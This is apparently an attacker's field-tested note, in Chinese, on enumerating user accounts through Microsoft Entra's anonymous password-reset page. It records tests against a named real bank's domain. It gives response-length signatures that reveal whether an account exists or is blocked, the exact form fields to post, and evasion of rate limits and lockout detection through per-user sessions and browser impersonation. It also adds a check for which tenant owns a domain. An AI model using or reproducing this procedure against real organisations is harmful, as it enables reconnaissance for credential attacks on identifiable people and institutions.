# Entra SSPR 用户名步骤枚举（实测）

## 适用条件
- 目标租户在 passwordreset.microsoftonline.com 匿名可达；
- 想知道某 UPN/邮箱是否属于该租户、账号是否被锁；
- 不想打 login.microsoftonline.com 的 ROPC（易触发租户级 50053）。

## 判据（ibercaja.es 实测，2026-11）
| 响应 | 语义 |
|---|---|
| 200 / 38,874B / CurrentViewName=ViewFederatedUser | 账号存在（联邦域，writeback 关闭） |
| 200 / 48,927B / UserIdErrorLabel=«inicio de sesión bloqueado» | 账号存在但禁止登录 |
| 200 / 48,861–48,869B / «no existe o no es apto» | 不存在或不适配 SSPR（共享邮箱/服务账号多为此类，存在假阴性） |

注意：页面 JS 里恒有 `GetCaptchaChallenge` 字符串，用它判验证码会 100% 假阳性；用响应长度/CurrentViewName。

## 请求流程（curl_cffi chrome131，每 UPN 新会话）
1. GET https://passwordreset.microsoftonline.com/ → 解析所有 `__VIEWSTATE`/`__EVENTVALIDATION`/`ctl00$...` 隐藏域；
2. POST 同 URL，form：
   - `__EVENTTARGET=ctl00$ContentPlaceholderMainContent$ButtonNext`
   - `ctl00$ContentPlaceholderMainContent$TextBoxUserIdentifier=<UPN>`
   - `ctl00$ContentPlaceholderMainContent$CurrentViewName=ViewUserIdentifierVerification`
   - `__EVENTARGUMENT=`、`__LASTFOCUS=`，其余隐藏域原样带上；
3. 读响应体长度 + CurrentViewName + UserIdErrorLabel。

## 性能与风险
- 1.2s 间隔 100 次：575s，约 10s/UPN，0 拦截、0 429、0 50053；
- 只验证存在性/状态，不产生锁定；但 writeback 关闭时无法进一步重置口令。

## 附：GetBrandingInfo 域归属
POST /Default.aspx/GetBrandingInfo {"tenantDomain":"","userName":"x@domain","isLocalAccount":false}
→ TenantBrandName=租户品牌 表示域名属于该租户；**对子域做后缀匹配**，必须用随机子域做对照。ibercaja.es 本身可能返回 401 Access is denied。